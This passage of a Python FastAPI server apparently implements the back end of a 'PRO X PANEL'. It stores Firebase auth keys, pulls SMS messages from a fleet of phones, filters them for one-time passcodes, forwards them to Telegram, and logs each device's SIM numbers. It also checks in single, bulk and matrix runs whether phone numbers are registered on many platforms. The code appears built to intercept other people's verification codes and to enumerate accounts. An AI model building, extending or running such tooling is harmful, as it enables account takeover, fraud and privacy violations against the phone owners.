        seen = conn.execute("SELECT COUNT(*) FROM firebase_sms_seen").fetchone()[0]
    return {"running": _firebase_worker_task is not None and not _firebase_worker_task.done(),
            "seen_messages": seen}


def _html_register_account(database_url: str, auth_key: str) -> str:
    host = database_url.split("/")[2].lower()
    encrypted = _fernet().encrypt(auth_key.encode())
    from datetime import datetime, timezone
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?) "
            "ON CONFLICT(host) DO UPDATE SET database_url=excluded.database_url, encrypted_auth=excluded.encrypted_auth, updated_at=excluded.updated_at",
            (host, database_url, encrypted, datetime.now(timezone.utc).isoformat())
        )
    _save_accounts_backup_file()
    audit_event("firebase.register", host)
    return host


def _nex_verdict(result: dict):
    status = str(result.get("status", "UNKNOWN")).upper()
    if status == "REGISTERED" or result.get("registered") is True:
        return "ACTIVE"
    if status == "NOT_REGISTERED" or result.get("fresh") is True:
        return "EMPTY"
    return "UNKNOWN"


def _nex_detail(result: dict) -> str:
    if result.get("detail"):
        return str(result["detail"])
    if result.get("error"):
        return str(result["error"])
    if result.get("setup_hint"):
        return str(result["setup_hint"])
    return ""


@app.get("/")
async def dashboard(request: Request):
    # Home page: the original PRO X PANEL dashboard, now rendered by Python.
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    stats = _html_stats()
    platforms, active, total = _html_platforms()
    try:
        snap = await _fetch_fleet_snapshot()
        devices = snap.get("devices", [])
        total_devices = len(devices)
        online_devices = sum(1 for d in devices if d.get("online"))
    except Exception:
        total_devices, online_devices = 0, 0
    ctx = _html_base_ctx(request, page="dashboard")
    ctx.update({
        "stats": {**stats, "total_devices": total_devices, "online_devices": online_devices},
        "platforms": platforms,
        "nex": {"active": active, "total": total},
        "accounts": _html_accounts(),
        "telegram": _html_telegram(),
        "recent_checks": stats["recent_checks"],
        "check_result": None,
    })
    return _render_page("dashboard.html", **ctx)


@app.get("/login")
async def login_page(request: Request):
    authed, _ = _html_auth(request)
    if authed:
        return RedirectResponse(url="/", status_code=302)
    ctx = _html_base_ctx(request)
    ctx["token_missing"] = not bool(os.getenv("DASHBOARD_TOKEN", "").strip())
    return _render_page("login.html", **ctx)


@app.post("/login")
async def login_submit(request: Request, token: str = Form(default="")):
    expected = os.getenv("DASHBOARD_TOKEN", "").strip()
    viewer = os.getenv("VIEWER_TOKEN", "").strip()
    supplied = (token or "").strip()
    if expected and supplied and secrets.compare_digest(supplied, expected):
        resp = RedirectResponse(url="/", status_code=302)
        resp.set_cookie("prox_token", supplied, httponly=True, samesite="lax", path="/", max_age=30 * 24 * 3600)
        return resp
    if viewer and supplied and secrets.compare_digest(supplied, viewer):
        resp = RedirectResponse(url="/", status_code=302)
        resp.set_cookie("prox_token", supplied, httponly=True, samesite="lax", path="/", max_age=30 * 24 * 3600)
        return resp
    ctx = _html_base_ctx(request)
    ctx["token_missing"] = not bool(expected)
    ctx["err"] = "Wrong token — please try again."
    return _render_page("login.html", status=401, **ctx)


@app.post("/logout")
async def logout_submit(request: Request):
    resp = RedirectResponse(url="/login", status_code=302)
    resp.delete_cookie("prox_token", path="/")
    return resp


@app.get("/checker")
async def checker_page(request: Request):
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    platforms, active, total = _html_platforms()
    stats = _html_stats()
    ctx = _html_base_ctx(request, page="checker")
    ctx.update({
        "platforms": platforms,
        "nex": {"active": active, "total": total, "browser": ""},
        "recent_checks": stats["recent_checks"],
        "result": None, "all_results": None, "phone": "", "selected_platform": "",
    })
    return _render_page("checker.html", **ctx)


@app.post("/checker")
async def checker_submit(request: Request, platform: str = Form(default=""), phone: str = Form(default="")):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    platforms, active, total = _html_platforms()
    stats = _html_stats()
    ctx = _html_base_ctx(request, page="checker")
    ctx.update({
        "platforms": platforms,
        "nex": {"active": active, "total": total, "browser": ""},
        "recent_checks": stats["recent_checks"],
        "result": None, "all_results": None,
        "phone": (phone or "").strip(), "selected_platform": (platform or "").strip(),
    })
    if not _NEX_AVAILABLE:
        ctx["err"] = "NexChecker engines failed to import on this server."
        return _render_page("checker.html", **ctx)
    key = _nex_resolve_platform(platform or "")
    if key is None:
        ctx["err"] = f"Unknown platform '{platform}'. Pick one from the list."
        return _render_page("checker.html", **ctx)
    try:
        clean_phone = _nex_clean_phone(phone)
    except HTTPException as exc:
        ctx["err"] = str(exc.detail)
        return _render_page("checker.html", **ctx)
    label = next((p["label"] for p in platforms if p["key"] == key), key)
    try:
        out = await _check_number_nex(_SimpleNamespace(service=key, number=clean_phone))
    except HTTPException as exc:
        ctx["err"] = str(exc.detail)
        return _render_page("checker.html", **ctx)
    ctx["result"] = {
        "platform": key,
        "platform_label": label,
        "phone": clean_phone,
        "verdict": out.get("verdict", "UNKNOWN"),
        "detail": out.get("detail") or "",
        "setup_hint": out.get("setup_hint") or "",
    }
    ctx["recent_checks"] = _html_stats()["recent_checks"]
    return _render_page("checker.html", **ctx)


@app.post("/checker/all")
async def checker_all_submit(request: Request, phone: str = Form(default="")):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    platforms, active, total = _html_platforms()
    stats = _html_stats()
    ctx = _html_base_ctx(request, page="checker")
    ctx.update({
        "platforms": platforms,
        "nex": {"active": active, "total": total, "browser": ""},
        "recent_checks": stats["recent_checks"],
        "result": None, "all_results": None,
        "phone": (phone or "").strip(), "selected_platform": "",
    })
    if not _NEX_AVAILABLE:
        ctx["err"] = "NexChecker engines failed to import on this server."
        return _render_page("checker.html", **ctx)
    try:
        clean_phone = _nex_clean_phone(phone)
    except HTTPException as exc:
        ctx["err"] = str(exc.detail)
        return _render_page("checker.html", **ctx)
    labels = {p["key"]: p["label"] for p in platforms}
    data = await _nex_check_all(clean_phone, timeout=25.0)
    rows = []
    for key, res in (data.get("platforms") or {}).items():
        rows.append({
            "label": labels.get(key, key),
            "verdict": _nex_verdict(res),
            "detail": _nex_detail(res),
        })
    ctx["all_results"] = rows
    return _render_page("checker.html", **ctx)


@app.get("/devices")
async def devices_page(request: Request, q: str = "", refresh: str = ""):
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    snap = await _fetch_fleet_snapshot(force_refresh=bool(refresh))
    devices = snap.get("devices", [])
    q_cf = (q or "").strip().casefold()
    if q_cf:
        devices = [d for d in devices if q_cf in
                   f"{d.get('id','')} {d.get('name','')} {d.get('phone','')} {d.get('sim0_phone','')} {d.get('sim1_phone','')} {d.get('model','')} {d.get('network','')} {d.get('host','')}".casefold()]
    ctx = _html_base_ctx(request, page="devices")
    ctx.update({
        "devices": devices,
        "total": len(devices),
        "online_count": sum(1 for d in devices if d.get("online")),
        "q": q or "",
        "accounts": _html_stats()["accounts"],
    })
    return _render_page("devices.html", **ctx)


@app.get("/sms")
async def sms_page(request: Request, q: str = "", otp_only: str = "", refresh: str = ""):
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    snap = await _fetch_fleet_snapshot(force_refresh=bool(refresh))
    messages = snap.get("messages", [])
    q_cf = (q or "").strip().casefold()
    otp = otp_only in ("1", "on", "true")
    out = []
    for m in messages:
        if m.get("is_ping"):
            continue
        if otp and not _dev_extract_otp(str(m.get("body", ""))):
            continue
        if q_cf and q_cf not in f"{m.get('sender','')} {m.get('body','')} {m.get('device_name','')} {m.get('device_id','')}".casefold():
            continue
        out.append(m)
    ctx = _html_base_ctx(request, page="sms")
    ctx.update({
        "messages": out[:100],
        "total": len(out),
        "q": q or "",
        "otp_only": otp,
        "accounts": _html_stats()["accounts"],
    })
    return _render_page("sms.html", **ctx)


@app.get("/accounts")
async def accounts_page(request: Request):
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    ctx = _html_base_ctx(request, page="accounts")
    ctx.update({"accounts": _html_accounts(), "worker": _html_worker()})
    return _render_page("accounts.html", **ctx)


@app.post("/accounts/add")
async def accounts_add_submit(request: Request, database_url: str = Form(default=""), auth_key: str = Form(default="")):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    url = (database_url or "").strip().rstrip("/")
    key = (auth_key or "").strip()
    from urllib.parse import urlparse as _urlparse
    _parsed = _urlparse(url)
    if _parsed.scheme != "https" or not _parsed.netloc or "." not in _parsed.netloc:
        return RedirectResponse(url="/accounts?err=Enter+a+valid+Firebase+database+URL", status_code=302)
    if not key:
        return RedirectResponse(url="/accounts?err=Enter+the+Firebase+auth+key", status_code=302)
    try:
        host = _html_register_account(url, key)
    except Exception as exc:
        log.warning("html.firebase.register_failed err=%s", type(exc).__name__)
        return RedirectResponse(url="/accounts?err=Could+not+register+that+account", status_code=302)
    return RedirectResponse(url=f"/accounts?msg=Account+{host}+connected", status_code=302)


@app.post("/accounts/delete")
async def accounts_delete_submit(request: Request, host: str = Form(default="")):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    with db_conn() as conn:
        conn.execute("DELETE FROM firebase_accounts WHERE host=?", ((host or "").lower(),))
    _save_accounts_backup_file()
    audit_event("firebase.delete", host or "")
    return RedirectResponse(url="/accounts?msg=Account+removed", status_code=302)


@app.post("/poll-now")
async def poll_now_submit(request: Request):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    await _firebase_poll_once()
    return RedirectResponse(url="/accounts?msg=Poll+finished", status_code=302)


@app.get("/settings")
async def settings_page(request: Request):
    blocked = _html_require(request)
    if blocked is not None:
        return blocked
    with db_conn() as conn:
        rows = conn.execute("SELECT key, value FROM system_settings").fetchall()
    settings = {r[0]: r[1] for r in rows}
    platforms, active, total = _html_platforms()
    ctx = _html_base_ctx(request, page="settings")
    ctx.update({
        "settings": settings,
        "alerts_paused": settings.get("alerts_paused", "0"),
        "dashboard_auth": bool(os.getenv("DASHBOARD_TOKEN", "").strip()),
        "telegram": _html_telegram(),
        "nex": {"active": active, "total": total},
        "accounts": _html_stats()["accounts"],
        "worker": _html_worker(),
        "uptime_seconds": round(time.monotonic() - APP_STARTED_AT, 1),
    })
    return _render_page("settings.html", **ctx)


@app.post("/settings/save")
async def settings_save_submit(request: Request, alerts_paused: str = Form(default="0")):
    blocked = _html_require(request, write=True)
    if blocked is not None:
        return blocked
    from datetime import datetime, timezone
    value = "1" if alerts_paused in ("1", "on", "true") else "0"
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO system_settings(key,value,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value, updated_at=excluded.updated_at",
            ("alerts_paused", value, datetime.now(timezone.utc).isoformat()),
        )
    audit_event("settings.update", f"alerts_paused={value}")
    return RedirectResponse(url="/settings?msg=Settings+saved", status_code=302)


@app.get("/api-check")
async def api_check_page():
    # Pure-HTML rewrite: the old api-check page (JavaScript) is retired.
    return RedirectResponse(url="/", status_code=302)


@app.get("/api/cache/stats", dependencies=[Depends(require_dashboard_auth)])
async def cache_stats():
    with db_conn() as conn:
        total = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
    return {"entries": total, "ttl_days": 7}

@app.delete("/api/cache", dependencies=[Depends(require_dashboard_auth)])
async def clear_cache():
    with db_conn() as conn:
        conn.execute("DELETE FROM check_cache")
    audit_event("cache.clear")
    return {"ok": True}


# --- PRO X V5 Features: Aliases, Notes, Bulk Check, Analytics & CSV Exports ---

class DeviceAliasRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    alias: str = Field(min_length=1, max_length=80)

class DeviceNoteRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    note: str = Field(default="", max_length=500)

class BulkCheckRequest(BaseModel):
    service: str = Field(min_length=1, max_length=80)
    numbers: list[str] = Field()

    @field_validator("service")
    @classmethod
    def clean_service(cls, value):
        return CheckRequest.clean_service(value)

@app.get("/api/devices/aliases", dependencies=[Depends(require_dashboard_auth)])
async def list_device_aliases():
    with db_conn() as conn:
        rows = conn.execute("SELECT device_key, alias, updated_at FROM device_aliases ORDER BY device_key").fetchall()
    return {"aliases": [{"device_key": r[0], "alias": r[1], "updated_at": r[2]} for r in rows]}

@app.put("/api/devices/aliases", dependencies=[Depends(require_dashboard_auth)])
async def set_device_alias(payload: DeviceAliasRequest):
    from datetime import datetime, timezone
    key = payload.device_key.strip()[:360]
    alias = payload.alias.strip()[:80]
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO device_aliases(device_key,alias,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(device_key) DO UPDATE SET alias=excluded.alias, updated_at=excluded.updated_at",
            (key, alias, now),
        )
    audit_event("device.alias.set", f"{key} -> {alias}")
    return {"ok": True, "device_key": key, "alias": alias}

@app.delete("/api/devices/aliases/{device_key:path}", dependencies=[Depends(require_dashboard_auth)])
async def delete_device_alias(device_key: str):
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM device_aliases WHERE device_key=?", (device_key.strip(),))
    audit_event("device.alias.delete", device_key)
    return {"ok": True, "deleted": cur.rowcount > 0}

@app.get("/api/devices/notes", dependencies=[Depends(require_dashboard_auth)])
async def list_device_notes():
    with db_conn() as conn:
        rows = conn.execute("SELECT device_key, note, updated_at FROM device_notes ORDER BY updated_at DESC").fetchall()
    return {"notes": [{"device_key": r[0], "note": r[1], "updated_at": r[2]} for r in rows]}

@app.put("/api/devices/notes", dependencies=[Depends(require_dashboard_auth)])
async def set_device_note(payload: DeviceNoteRequest):
    from datetime import datetime, timezone
    key = payload.device_key.strip()[:360]
    note = payload.note.strip()[:500]
    with db_conn() as conn:
        if not note:
            conn.execute("DELETE FROM device_notes WHERE device_key=?", (key,))
        else:
            conn.execute(
                "INSERT INTO device_notes(device_key,note,updated_at) VALUES(?,?,?) "
                "ON CONFLICT(device_key) DO UPDATE SET note=excluded.note, updated_at=excluded.updated_at",
                (key, note, datetime.now(timezone.utc).isoformat()),
            )
    audit_event("device.note.update", key)
    return {"ok": True, "device_key": key, "note": note}

@app.post("/api/check/bulk", dependencies=[Depends(require_dashboard_auth)])
async def bulk_check_numbers(payload: BulkCheckRequest):
    results = []
    active = empty = unknown = errors = 0
    seen_nums = set()
    clean_nums = []
    for raw in payload.numbers:
        digits = re.sub(r"\D", "", str(raw or ""))
        if 10 <= len(digits) <= 15 and digits not in seen_nums:
            seen_nums.add(digits)
            clean_nums.append(digits)
    for num in clean_nums:
        cached = cache_get(payload.service, num)
        if cached:
            res = cached
        else:
            try:
                req = CheckRequest(service=payload.service, number=num)
                res = await _check_number_nex(req)
            except HTTPException as exc:
                errors += 1
                unknown += 1
                results.append({"service": payload.service, "number": num, "verdict": "ERROR", "detail": exc.detail})
                continue
        v = res.get("verdict", "UNKNOWN")
        if v == "ACTIVE":
            active += 1
        elif v == "EMPTY":
            empty += 1
        else:
            unknown += 1
        results.append(res)
    audit_event("check.bulk", f"service={payload.service} count={len(clean_nums)} active={active} empty={empty}")
    return {
        "ok": True,
        "service": payload.service,
        "total": len(clean_nums),
        "active": active,
        "empty": empty,
        "unknown": unknown,
        "errors": errors,
        "results": results,
    }

@app.get("/api/stats", dependencies=[Depends(require_dashboard_auth)])
async def analytics_stats():
    with db_conn() as conn:
        total_checks = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
        active_checks = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='ACTIVE'").fetchone()[0]
        empty_checks = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='EMPTY'").fetchone()[0]
        top_services = conn.execute(
            "SELECT service, COUNT(*) as c FROM check_cache GROUP BY service ORDER BY c DESC LIMIT 8"
        ).fetchall()
        accounts = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
        seen_sms = conn.execute("SELECT COUNT(*) FROM firebase_sms_seen").fetchone()[0]
        deliveries = conn.execute("SELECT COUNT(*) FROM firebase_sms_deliveries").fetchone()[0]
        watches = conn.execute("SELECT COUNT(*) FROM telegram_device_watches WHERE enabled=1").fetchone()[0]
        aliases = conn.execute("SELECT COUNT(*) FROM device_aliases").fetchone()[0]
        notes = conn.execute("SELECT COUNT(*) FROM device_notes").fetchone()[0]
    return {
        "ok": True,
        "uptime_seconds": round(time.monotonic() - APP_STARTED_AT, 2),
        "checks": {
            "total": total_checks,
            "active": active_checks,
            "empty": empty_checks,
            "top_services": [{"service": r[0], "count": r[1]} for r in top_services],
        },
        "firebase": {
            "accounts": accounts,
            "seen_sms": seen_sms,
            "telegram_deliveries": deliveries,
            "watched_devices": watches,
            "aliases": aliases,
            "notes": notes,
        },
    }

@app.get("/api/export/checks.csv", dependencies=[Depends(require_dashboard_auth)])
async def export_checks_csv():
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT service, number, verdict, operator, is_registered, in_database, checked_at "
            "FROM check_cache ORDER BY checked_at DESC"
        ).fetchall()
    buf = io.StringIO()
    writer = csv.writer(buf)
    writer.writerow(["service", "number", "verdict", "operator", "is_registered", "in_database", "checked_at"])
    writer.writerows(rows)
    buf.seek(0)
    audit_event("export.checks_csv", f"rows={len(rows)}")
    return StreamingResponse(
        iter([buf.getvalue()]),
        media_type="text/csv",
        headers={"Content-Disposition": 'attachment; filename="prox_checks_export.csv"'},
    )

@app.get("/api/export/audit.csv", dependencies=[Depends(require_dashboard_auth)])
async def export_audit_csv():
    with db_conn() as conn:
        rows = conn.execute("SELECT id, at, actor, action, detail FROM audit_log ORDER BY id DESC LIMIT 2000").fetchall()
    buf = io.StringIO()
    writer = csv.writer(buf)
    writer.writerow(["id", "at", "actor", "action", "detail"])
    writer.writerows(rows)
    buf.seek(0)
    return StreamingResponse(
        iter([buf.getvalue()]),
        media_type="text/csv",
        headers={"Content-Disposition": 'attachment; filename="prox_audit_export.csv"'},
    )

@app.get("/api/ops/db-info", dependencies=[Depends(require_dashboard_auth)])
async def db_info():
    p = Path(DB_PATH)
    size_bytes = p.stat().st_size if p.exists() else 0
    with db_conn() as conn:
        journal = conn.execute("PRAGMA journal_mode").fetchone()[0]
    return {"ok": True, "db_size_bytes": size_bytes, "journal_mode": journal}


# --- PRO X V6 Legend Features: Device Tags, Unified Inventory, Watch Toggle, Check History & DB Vacuum ---

class DeviceTagRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    tag: str = Field(default="", max_length=40)

class DeviceWatchToggleRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    enabled: bool = True

@app.get("/api/devices/tags", dependencies=[Depends(require_dashboard_auth)])
async def list_device_tags():
    with db_conn() as conn:
        rows = conn.execute("SELECT device_key, tag, updated_at FROM device_tags ORDER BY tag, device_key").fetchall()
    return {"tags": [{"device_key": r[0], "tag": r[1], "updated_at": r[2]} for r in rows]}

@app.put("/api/devices/tags", dependencies=[Depends(require_dashboard_auth)])
async def set_device_tag(payload: DeviceTagRequest):
    from datetime import datetime, timezone
    key = payload.device_key.strip()[:360]
    tag = payload.tag.strip()[:40]
    with db_conn() as conn:
        if not tag:
            conn.execute("DELETE FROM device_tags WHERE device_key=?", (key,))
        else:
            conn.execute(
                "INSERT INTO device_tags(device_key,tag,updated_at) VALUES(?,?,?) "
                "ON CONFLICT(device_key) DO UPDATE SET tag=excluded.tag, updated_at=excluded.updated_at",
                (key, tag, datetime.now(timezone.utc).isoformat()),
            )
    audit_event("device.tag.update", f"{key} -> {tag or 'cleared'}")
    return {"ok": True, "device_key": key, "tag": tag}

@app.put("/api/devices/watch", dependencies=[Depends(require_dashboard_auth)])
async def toggle_device_watch(payload: DeviceWatchToggleRequest):
    from datetime import datetime, timezone
    key = payload.device_key.strip()[:360]
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO telegram_device_watches(device_key,enabled,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(device_key) DO UPDATE SET enabled=excluded.enabled, updated_at=excluded.updated_at",
            (key, 1 if payload.enabled else 0, now),
        )
    audit_event("device.watch.api", f"{key} enabled={payload.enabled}")
    return {"ok": True, "device_key": key, "enabled": payload.enabled}

@app.get("/api/devices/inventory", dependencies=[Depends(require_dashboard_auth)])
async def unified_device_inventory(online_only: bool = False, tag: str = "", q: str = ""):
    try:
        from .telegram_control import DEVICE_NODES, _device_name, _device_phone, _is_online
    except ImportError:
        from telegram_control import DEVICE_NODES, _device_name, _device_phone, _is_online

    with db_conn() as conn:
        accounts = conn.execute("SELECT host,database_url,encrypted_auth FROM firebase_accounts ORDER BY host").fetchall()
        aliases = {r[0]: r[1] for r in conn.execute("SELECT device_key, alias FROM device_aliases").fetchall()}
        notes = {r[0]: r[1] for r in conn.execute("SELECT device_key, note FROM device_notes").fetchall()}
        tags = {r[0]: r[1] for r in conn.execute("SELECT device_key, tag FROM device_tags").fetchall()}
        watches = {r[0] for r in conn.execute("SELECT device_key FROM telegram_device_watches WHERE enabled=1").fetchall()}
        web_favs = {r[0] for r in conn.execute("SELECT device_id FROM website_device_favorites").fetchall()}
        verified_rows = conn.execute("SELECT device_key, device_id, sim_slot, phone FROM verified_device_numbers ORDER BY sim_slot ASC").fetchall()
        verified_slots_by_key = defaultdict(dict)
        verified_slots_by_id = defaultdict(dict)
        for r_k, r_id, r_sim, r_ph in verified_rows:
            verified_slots_by_key[r_k][int(r_sim)] = r_ph
            verified_slots_by_id[r_id][int(r_sim)] = r_ph

    devices = []
    errors = 0
    async with httpx.AsyncClient(timeout=httpx.Timeout(12, connect=6)) as client:
        for host, database_url, encrypted_auth in accounts:
            try:
                auth = _fernet().decrypt(bytes(encrypted_auth)).decode()
                records = None
                for node in DEVICE_NODES:
                    resp = await client.get(
                        f"{database_url}/{quote(node, safe='')}.json",
                        params={"auth": auth},
                        headers={"Accept": "application/json"},
                    )
                    if resp.status_code in (401, 403):
                        errors += 1
                        break
                    if resp.status_code == 404:
                        continue
                    if resp.status_code != 200:
                        errors += 1
                        continue
                    val = resp.json()
                    if isinstance(val, dict) and val:
                        records = val
                        break
                if not isinstance(records, dict):
                    continue
                for device_id, raw in records.items():
                    if not isinstance(raw, dict):
                        continue
                    did = str(device_id)
                    dkey = f"{host}:{did}"
                    slot_map = {**verified_slots_by_id.get(did, {}), **verified_slots_by_key.get(dkey, {})}
                    sim0_p = slot_map.get(0, "")
                    sim1_p = slot_map.get(1, "")
                    raw_sims = raw.get("sims")
                    if isinstance(raw_sims, dict):
                        raw_sims = list(raw_sims.values())
                    if isinstance(raw_sims, list):
                        if len(raw_sims) > 0 and not sim0_p:
                            s0 = raw_sims[0]
                            sim0_p = _device_phone(s0) if isinstance(s0, dict) else _device_phone({"phone": str(s0)})
                        if len(raw_sims) > 1 and not sim1_p:
                            s1 = raw_sims[1]
                            sim1_p = _device_phone(s1) if isinstance(s1, dict) else _device_phone({"phone": str(s1)})
                    primary_p = sim0_p or sim1_p or _device_phone(raw)
                    all_p = list(dict.fromkeys([p for p in [sim0_p, sim1_p, _device_phone(raw)] if p]))
                    devices.append({
                        "device_key": dkey,
                        "id": did,
                        "host": host,
                        "name": _device_name(raw, did),
                        "alias": aliases.get(dkey, ""),
                        "tag": tags.get(dkey, ""),
                        "note": notes.get(dkey, ""),
                        "phone": primary_p,
                        "sim0_phone": sim0_p,
                        "sim1_phone": sim1_p,
                        "all_phones": all_p,
                        "verified_phone": sim0_p or sim1_p,
                        "online": _is_online(raw),
                        "watched": dkey in watches,
                        "favorite": (did in web_favs),
                        "model": str(raw.get("model") or raw.get("deviceModel") or raw.get("modelName") or ""),
                        "brand": str(raw.get("brand") or ""),
                    })
            except Exception:
                errors += 1

    q_cf = q.strip().casefold()
    tag_cf = tag.strip().casefold()
    filtered = []
    for d in devices:
        if online_only and not d["online"]:
            continue
        if tag_cf and d["tag"].casefold() != tag_cf:
            continue
        if q_cf:
            hay = f"{d['id']} {d['name']} {d['alias']} {d['phone']} {d['model']} {d['tag']} {d['host']}".casefold()
            if q_cf not in hay:
                continue
        filtered.append(d)
    return {"ok": True, "total": len(filtered), "errors": errors, "devices": filtered}

@app.get("/api/checks/history", dependencies=[Depends(require_dashboard_auth)])
async def check_history(verdict: str = "", q: str = "", limit: int = 50):
    limit = max(1, min(int(limit), 200))
    clauses = []
    params = []
    v = verdict.strip().upper()
    if v in ("ACTIVE", "EMPTY"):
        clauses.append("verdict=?")
        params.append(v)
    q_s = q.strip()
    if q_s:
        clauses.append("(service LIKE ? OR number LIKE ? OR COALESCE(operator,'') LIKE ?)")
        like = f"%{q_s}%"
        params.extend([like, like, like])
    where = ("WHERE " + " AND ".join(clauses)) if clauses else ""
    sql = f"SELECT service, number, verdict, operator, is_registered, in_database, checked_at FROM check_cache {where} ORDER BY checked_at DESC LIMIT ?"
    params.append(limit)
    with db_conn() as conn:
        rows = conn.execute(sql, params).fetchall()
    return {
        "ok": True,
        "items": [
            {
                "service": r[0], "number": r[1], "verdict": r[2], "operator": r[3],
                "is_registered": None if r[4] is None else bool(r[4]),
                "in_database": None if r[5] is None else bool(r[5]),
                "checked_at": r[6],
            }
            for r in rows
        ],
    }

@app.post("/api/ops/vacuum", dependencies=[Depends(require_dashboard_auth)])
async def ops_vacuum():
    from datetime import datetime, timezone, timedelta
    cutoff = (datetime.now(timezone.utc) - timedelta(days=7)).isoformat()
    with db_conn() as conn:
        expired = conn.execute("DELETE FROM check_cache WHERE checked_at < ?", (cutoff,)).rowcount
        conn.execute("PRAGMA optimize")
    p = Path(DB_PATH)
    size_bytes = p.stat().st_size if p.exists() else 0
    audit_event("ops.vacuum", f"expired_cache_removed={expired}")
    return {"ok": True, "expired_cache_removed": expired, "db_size_bytes": size_bytes}


# --- PRO X V7 Ultimate Features: Multi-Service Matrix, Presets, Live SMS Event Feed, Settings, Snapshot Backup/Restore & Manual Poll ---

class MatrixCheckRequest(BaseModel):
    services: list[str] = Field()
    numbers: list[str] = Field()

class PresetSaveRequest(BaseModel):
    name: str = Field(min_length=1, max_length=50)
    services: list[str] = Field()

class SystemSettingRequest(BaseModel):
    key: str = Field(min_length=1, max_length=60)
    value: str = Field(default="", max_length=200)

class SnapshotImportRequest(BaseModel):
    aliases: list[dict] = Field(default_factory=list)
    tags: list[dict] = Field(default_factory=list)
    notes: list[dict] = Field(default_factory=list)
    watches: list[dict] = Field(default_factory=list)
    presets: list[dict] = Field(default_factory=list)
    providers: list[dict] = Field(default_factory=list)
    all_providers: bool = False

@app.post("/api/check/matrix", dependencies=[Depends(require_dashboard_auth)])
async def matrix_check_numbers(payload: MatrixCheckRequest):
    clean_services = []
    for s in payload.services:
        try:
            clean_services.append(CheckRequest.clean_service(s))
        except Exception:
            continue
    clean_services = list(dict.fromkeys(clean_services))[:12]
    clean_numbers = []
    for n in payload.numbers:
        digits = re.sub(r"\D", "", str(n or ""))
        if 10 <= len(digits) <= 15 and digits not in clean_numbers:
            clean_numbers.append(digits)
    clean_numbers = clean_numbers[:15]
    if not clean_services or not clean_numbers:
        raise HTTPException(400, "Provide valid services and 10-15 digit phone numbers")

    matrix = {}
    summary = {"total_cells": 0, "active": 0, "empty": 0, "unknown": 0}
    for num in clean_numbers:
        matrix[num] = {}
        for svc in clean_services:
            summary["total_cells"] += 1
            cached = cache_get(svc, num)
            if cached:
                res = cached
            else:
                try:
                    res = await _check_number_nex(CheckRequest(service=svc, number=num))
                except HTTPException as exc:
                    res = {"service": svc, "number": num, "verdict": "ERROR", "detail": exc.detail}
            v = res.get("verdict", "UNKNOWN")
            if v == "ACTIVE":
                summary["active"] += 1
            elif v == "EMPTY":
                summary["empty"] += 1
            else:
                summary["unknown"] += 1
            matrix[num][svc] = {
                "verdict": v,
                "operator": res.get("operator"),
                "cached": bool(res.get("cached")),
            }
    audit_event("check.matrix", f"numbers={len(clean_numbers)} services={len(clean_services)} active={summary['active']}")
    return {"ok": True, "services": clean_services, "numbers": clean_numbers, "summary": summary, "matrix": matrix}

@app.get("/api/presets", dependencies=[Depends(require_dashboard_auth)])
async def list_presets():
    with db_conn() as conn:
        rows = conn.execute("SELECT name, services_json, updated_at FROM check_presets ORDER BY name").fetchall()
    presets = []
    for name, sjson, updated_at in rows:
        try:
            svcs = json.loads(sjson)
        except Exception:
            svcs = []
        presets.append({"name": name, "services": svcs, "updated_at": updated_at})
    return {"ok": True, "presets": presets}

@app.put("/api/presets", dependencies=[Depends(require_dashboard_auth)])
async def save_preset(payload: PresetSaveRequest):
    from datetime import datetime, timezone
    name = payload.name.strip()[:50]
    svcs = [CheckRequest.clean_service(s) for s in payload.services if str(s).strip()][:20]
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO check_presets(name,services_json,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(name) DO UPDATE SET services_json=excluded.services_json, updated_at=excluded.updated_at",
            (name, json.dumps(svcs), now),
        )
    audit_event("preset.save", f"{name} ({len(svcs)} services)")
    return {"ok": True, "name": name, "services": svcs}

@app.delete("/api/presets/{name}", dependencies=[Depends(require_dashboard_auth)])
async def delete_preset(name: str):
    with db_conn() as conn:
        cur = conn.execute("DELETE FROM check_presets WHERE name=?", (name.strip(),))
    return {"ok": True, "deleted": cur.rowcount > 0}

@app.get("/api/sms/feed", dependencies=[Depends(require_dashboard_auth)])
async def get_sms_event_feed(limit: int = 50, q: str = ""):
    limit = max(1, min(int(limit), 200))
    q_s = q.strip()
    with db_conn() as conn:
        if q_s:
            like = f"%{q_s}%"
            rows = conn.execute(
                "SELECT id, at, device_key, device_id, device_name, database_host, sender, timestamp, forwarded "
                "FROM sms_event_feed WHERE (device_id LIKE ? OR device_name LIKE ? OR sender LIKE ? OR database_host LIKE ?) "
                "ORDER BY id DESC LIMIT ?",
                (like, like, like, like, limit),
            ).fetchall()
        else:
            rows = conn.execute(
                "SELECT id, at, device_key, device_id, device_name, database_host, sender, timestamp, forwarded "
